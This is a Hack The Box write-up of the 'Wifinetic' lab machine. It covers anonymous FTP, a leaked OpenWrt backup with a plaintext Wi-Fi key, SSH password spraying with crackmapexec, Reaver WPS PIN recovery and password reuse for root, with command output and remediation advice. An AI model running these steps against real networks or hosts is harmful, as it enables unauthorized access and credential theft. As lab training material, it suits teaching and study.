---
slug: "hackthebox/machines/htb-wifinetic"
event: "hack-the-box-machines"
title: "HTB Wifinetic Writeup"
summary: "Linux writeup covering anonymous FTP, a leaked OpenWrt backup, credential reuse, and WPS PIN recovery with Reaver for root."
date: 2026-12-04
tags:
  - htb
  - linux
  - ftp
  - openwrt
  - wireless
  - wps
  - credential-reuse
  - privilege-escalation
category: "hack-the-box"
difficulty: "easy"
platform: "hackthebox"
boxImage: "/images/writeups/hackthebox/wifinetic/cover.webp"
draft: false
---
# Machine Information

|Item|Value|
|---|---|
|Machine|Wifinetic|
|Platform|Hack The Box|
|Difficulty|Easy|
|OS|Ubuntu 20.04.6 LTS (kernel 5.4.0-162-generic)|
|Target IP|`10.129.229.90`|
|Open Ports|21/tcp (FTP), 22/tcp (SSH), 53/tcp|
|Initial Access|Anonymous FTP → leaked OpenWrt backup → credential reuse|
|Privilege Escalation|WPS PIN recovery with Reaver → recovered PSK reused as root password|
|User Flag|`[REDACTED_FLAG]`|
|Root Flag|`[REDACTED_FLAG]`|

---

# Summary

Wifinetic combines a leaked OpenWrt configuration backup with wireless-specific attack tooling. The intended path is:

1. Anonymous FTP exposes an OpenWrt backup archive.
2. The backup contains the WPA pre-shared key (PSK) and the system `passwd` file.
3. The Wi-Fi PSK is reused as an SSH password for the `netadmin` user.
4. From the shell, a virtual wireless AP is visible; WPS is enabled, so Reaver recovers the WPS PIN and the AP's WPA PSK.
5. That recovered PSK is reused as the `root` password.

The box is a good demonstration of credential reuse across multiple trust boundaries: Wi-Fi → SSH → local root.

---

# Attack Chain

```text
21/tcp vsftpd (anonymous login)
        |
backup-OpenWrt-2023-07-26.tar
        |
etc/config/wireless (plaintext PSK) + etc/passwd (netadmin)
        |
SSH as netadmin (PSK reuse)
        |
user flag
        |
iw dev / ip a (virtual AP, mon0 monitor interface)
        |
Reaver WPS PIN recovery
        |
AP PSK recovered over the air
        |
su - as root (PSK reuse)
```

---

# Recon

```bash
ping 10.129.229.90
```

```text
64 bytes from 10.129.229.90: icmp_seq=1 ttl=63 time=257 ms
64 bytes from 10.129.229.90: icmp_seq=2 ttl=63 time=399 ms
64 bytes from 10.129.229.90: icmp_seq=3 ttl=63 time=354 ms
```

The `ttl=63` is consistent with a Linux host one hop behind the HTB gateway.

A full-range scan was attempted, but it did not return usable output in the session. A default top-port scan was used instead:

```bash
nmap -sC -sV 10.129.229.90
```

```text
PORT   STATE SERVICE    VERSION
21/tcp open  ftp        vsftpd 3.0.3
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
| -rw-r--r--    1 ftp      ftp          4434 Jul 31  2023 MigrateOpenWrt.txt
| -rw-r--r--    1 ftp      ftp       2501210 Jul 31  2023 ProjectGreatMigration.pdf
| -rw-r--r--    1 ftp      ftp         60857 Jul 31  2023 ProjectOpenWRT.pdf
| -rw-r--r--    1 ftp      ftp         40960 Sep 11  2023 backup-OpenWrt-2023-07-26.tar
|_-rw-r--r--    1 ftp      ftp         52946 Jul 31  2023 employees_wellness.pdf
22/tcp open  ssh        OpenSSH 8.2p1 Ubuntu 4ubuntu0.9 (Ubuntu Linux; protocol 2.0)
53/tcp open  tcpwrapped
```

![Nmap service scan](/images/writeups/hackthebox/wifinetic/pasted-image-20261203182111.png)

Key observations:

- FTP on 21 allows anonymous login and exposes several documents plus an OpenWrt backup archive.
- SSH on 22 identifies the OS as Ubuntu 20.04 with OpenSSH 8.2p1.
- DNS on 53 is `tcpwrapped`: TCP connections are accepted but immediately closed, so it is not immediately useful.

The presence of `backup-OpenWrt-2023-07-26.tar` suggests the box theme is wireless/router configuration.

---

# Service Enumeration

## FTP

Anonymous access works with the `Anonymous` account. The username is case-sensitive here; `anonymus` returns `530 This FTP server is anonymous only`.

```bash
ftp 10.129.229.90
```

```text
Name (10.129.229.90:kali): Anonymous
230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.
ftp> ls
-rw-r--r--    1 ftp      ftp          4434 Jul 31  2023 MigrateOpenWrt.txt
-rw-r--r--    1 ftp      ftp       2501210 Jul 31  2023 ProjectGreatMigration.pdf
-rw-r--r--    1 ftp      ftp         60857 Jul 31  2023 ProjectOpenWRT.pdf
-rw-r--r--    1 ftp      ftp         40960 Sep 11  2023 backup-OpenWrt-2023-07-26.tar
-rw-r--r--    1 ftp      ftp         52946 Jul 31  2023 employees_wellness.pdf
226 Directory send OK.
```

All files were pulled locally:

```bash
ftp> mget *
```

![FTP file transfer](/images/writeups/hackthebox/wifinetic/pasted-image-20261203182439.png)

The `tar` archive is the highest-value artifact. Router backups routinely contain plaintext configuration, keys, and account information.

## OpenWrt Backup Analysis

`MigrateOpenWrt.txt` was reviewed first. It is a migration checklist that explicitly references testing Wi-Fi security with the Reaver tool, which is a strong hint that WPS/Wi-Fi attacking is part of the intended path.

The archive was then extracted:

```bash
tar -xvf backup-OpenWrt-2023-07-26.tar
```

```text
./etc/config/system
./etc/config/wireless
./etc/config/firewall
./etc/config/network
./etc/config/uhttpd
./etc/config/dropbear
./etc/uhttpd.key
./etc/uhttpd.crt
./etc/passwd
./etc/dropbear/dropbear_ed25519_host_key
./etc/dropbear/dropbear_rsa_host_key
```

The wireless configuration is the most sensitive file:

```bash
cat etc/config/wireless
```

![Leaked wireless configuration](/images/writeups/hackthebox/wifinetic/pasted-image-20261203182841.png)

Findings:

- SSID: `OpenWrt`
- Encryption: `psk` (WPA/WPA2 pre-shared key)
- PSK exposed in plaintext as `VeRyUniUqWiFIPasswrd1!`, the same key for the AP and station interface
- WPS push-button enabled: `option wps_pushbutton '1'`
- Wireless devices are virtual (`mac80211_hwsim`), which explains why this is a lab-friendly wireless target

The system account database was also reviewed:

```bash
cat etc/passwd
```

```text
root:x:0:0:root:/root:/bin/ash
daemon:*:1:1:daemon:/var:/bin/false
ftp:*:55:55:ftp:/home/ftp:/bin/false
network:*:101:101:network:/var:/bin/false
nobody:*:65534:65534:nobody:/var:/bin/false
ntp:x:123:123:ntp:/var/run/ntp:/bin/false
dnsmasq:x:453:453:dnsmasq:/var/run/dnsmasq:/bin/false
logd:x:514:514:logd:/var/run/logd:/bin/false
ubus:x:81:81:ubus:/var/run/ubus:/bin/false
netadmin:x:999:999::/home/netadmin:/bin/false
```

The only non-system account is `netadmin`, which is the actionable username for password spraying.

---

# Initial Foothold

The leaked Wi-Fi PSK is a plaintext secret and `netadmin` is the only real user, so credential reuse against SSH is the natural next step.

```bash
crackmapexec ssh 10.129.229.90 -u user.txt -p 'VeRyUniUqWiFIPasswrd1!'
```

```text
SSH 10.129.229.90 [*] SSH-2.0-OpenSSH_8.2p1 Ubuntu-4ubuntu0.9
SSH 10.129.229.90 [-] root:VeRyUniUqWiFIPasswrd1! Authentication failed.
SSH 10.129.229.90 [-] ftp:VeRyUniUqWiFIPasswrd1! Authentication failed.
SSH 10.129.229.90 [-] dnsmasq:VeRyUniUqWiFIPasswrd1! Authentication failed.
SSH 10.129.229.90 [+] netadmin:VeRyUniUqWiFIPasswrd1!
```

The Wi-Fi PSK is reused as `netadmin`'s SSH password.

```bash
ssh netadmin@10.129.229.90
```

```text
Welcome to Ubuntu 20.04.6 LTS (GNU/Linux 5.4.0-162-generic x86_64)

  IPv4 address for eth0:  10.129.229.90
  IPv6 address for eth0:  dead:beef::a0de:adff:fe6c:3a4d
  IPv4 address for wlan0: 192.168.1.1
  IPv4 address for wlan1: 192.168.1.23
```

The login banner reveals two wireless interfaces with private IPs (`wlan0` = `192.168.1.1`, `wlan1` = `192.168.1.23`), confirming this host acts as the wireless AP/router for its own virtual network, consistent with the OpenWrt backup.

## User Flag

```bash
cat user.txt
```

```text
[REDACTED_FLAG]
```

---

# Wireless Network Enumeration

```bash
iw dev
```

```text
phy#2
        Interface mon0
                addr 02:00:00:00:02:00
                type monitor
        Interface wlan2
                addr 02:00:00:00:02:00
                type managed
phy#1
        Interface wlan1
                addr 02:00:00:00:01:00
                type managed
phy#0
        Interface wlan0
                addr 02:00:00:00:00:00
                ssid OpenWrt
                type AP
                channel 1 (2412 MHz), width: 20 MHz (no HT)
```

```bash
ip a
```

```text
2: eth0    inet 10.129.229.90/16 dynamic
3: wlan0   inet 192.168.1.1/24    link/ether 02:00:00:00:00:00
4: wlan1   inet 192.168.1.23/24   link/ether 02:00:00:00:01:00
5: wlan2   <NO-CARRIER> state DOWN
7: mon0    link/ieee802.11/radiotap 02:00:00:00:02:00
```

Key observations:

- `wlan0` is an AP with SSID `OpenWrt`, BSSID `02:00:00:00:00:00`, on channel 1.
- `wlan1` is a managed interface already associated to that AP, holding `192.168.1.23`.
- `mon0` is a monitor-mode interface, ideal for injecting 802.11 frames, which Reaver requires.
- The AP BSSID matches `wifinet0` in the leaked backup.

```bash
iw dev wlan1 link
```

```text
Connected to 02:00:00:00:00:00 (on wlan1)
        SSID: OpenWrt
        freq: 2412
        signal: -30 dBm
```

Routing and ARP confirm the host is dual-homed: HTB network via `eth0`, wireless LAN via `wlan0`/`wlan1`, with the only remote neighbor being the HTB gateway.

```bash
ip route; arp -n
```

```text
default via 10.129.0.1 dev eth0
10.129.0.0/16 dev eth0 proto kernel scope link src 10.129.229.90
192.168.1.0/24 dev wlan0 proto kernel scope link src 192.168.1.1
192.168.1.0/24 dev wlan1 proto kernel scope link src 192.168.1.23
```

`netadmin` could not read the local supplicant config:

```bash
cat /etc/wpa_supplicant.conf
# cat: /etc/wpa_supplicant.conf: Permission denied
```

This is why the attack shifts to recovering the key over the air rather than reading it from disk.

---

# WPS Security Analysis

Reaver was already installed on the target, as hinted by `MigrateOpenWrt.txt`.

```bash
reaver
```

```text
Reaver v1.6.5 WiFi Protected Setup Attack Tool
Copyright (c) 2011, Tactical Network Solutions, Craig Heffner

Required Arguments:
        -i, --interface=<wlan>          Name of the monitor-mode interface to use
        -b, --bssid=<mac>               BSSID of the target AP
```

The leaked OpenWrt config showed `option wps_pushbutton '1'`, meaning WPS is enabled on the AP. WPS PIN authentication validates the PIN in two halves and leaks enough information to recover it quickly, and Pixie Dust can be even faster on weak implementations.

```bash
reaver -i mon0 -b 02:00:00:00:00:00 -vv
```

```text
[+] Waiting for beacon from 02:00:00:00:00:00
[+] Switching mon0 to channel 1
[+] Trying pin "12345670"
[+] Associated with 02:00:00:00:00:00 (ESSID: OpenWrt)
[+] Received M1 message
[+] Received M3 message
[+] Received M5 message
[+] Received M7 message
[+] Pin cracked in 2 seconds
[+] WPS PIN: '12345670'
[+] WPA PSK: 'WhatIsRealAnDWhAtIsNot51121!'
[+] AP SSID: 'OpenWrt'
```

![Reaver PIN recovery](/images/writeups/hackthebox/wifinetic/pasted-image-20261203184752.png)

Results:

- WPS PIN: `12345670` (a default/trivial PIN)
- WPA PSK: `WhatIsRealAnDWhAtIsNot51121!`, recovered in about 2 seconds
- SSID: `OpenWrt`

This is the critical pivot: the PSK recovered over the air is a new secret that was not in the FTP backup, which contained a different PSK.

---

# Privilege Escalation

```bash
sudo -l
```

```text
[sudo] password for netadmin:
Sorry, user netadmin may not run sudo on wifinetic.
```

`netadmin` is not in the sudoers file, so no sudo path exists. The next test is password reuse against `root` via `su`. The FTP-derived PSK failed; the WPS-derived PSK worked.

```bash
su -
```

```text
Password:
root@wifinetic:~#
```

![Root shell via su](/images/writeups/hackthebox/wifinetic/pasted-image-20261203184947.png)

The WPS-recovered PSK is the root password. The credential-reuse chain is WiFi PSK → SSH (`netadmin`) → WPS-recovered PSK → `root`.

## Root Flag

```bash
cat root.txt
```

```text
[REDACTED_FLAG]
```

---

# Conclusion

The compromise chain was:

1. Anonymous FTP exposed an OpenWrt backup archive.
2. Backup analysis revealed the WPA PSK and the only real account, `netadmin`.
3. Password spraying with `crackmapexec ssh` confirmed the WiFi PSK was reused as `netadmin`'s SSH password, giving a shell and the user flag.
4. Wireless enumeration (`iw dev`, `ip a`, `iw dev wlan1 link`) identified a WPS-enabled virtual AP (`OpenWrt`, BSSID `02:00:00:00:00:00`) and a monitor interface, `mon0`.
5. Reaver cracked the WPS PIN (`12345670`) and recovered the AP's WPA PSK in about 2 seconds.
6. Credential reuse of the WPS-derived PSK as the root password via `su -` gave root and the root flag.

## Remediation

- Do not store plaintext PSKs in backups reachable from anonymous services. Encrypt or restrict backup archives.
- Disable anonymous FTP unless explicitly required, and never expose configuration backups through it.
- Disable WPS on access points. If it must exist, use a non-default PIN, enforce lockouts, and prefer PBC-only with strict rate limiting. Default PINs like `12345670` are trivially recovered.
- Never reuse wireless PSKs as OS account passwords. Use unique, generated credentials per service and per account.
- Apply least privilege: `netadmin` had no sudo rights, but the reused root password made that moot. Password reuse defeated the intended privilege boundary.
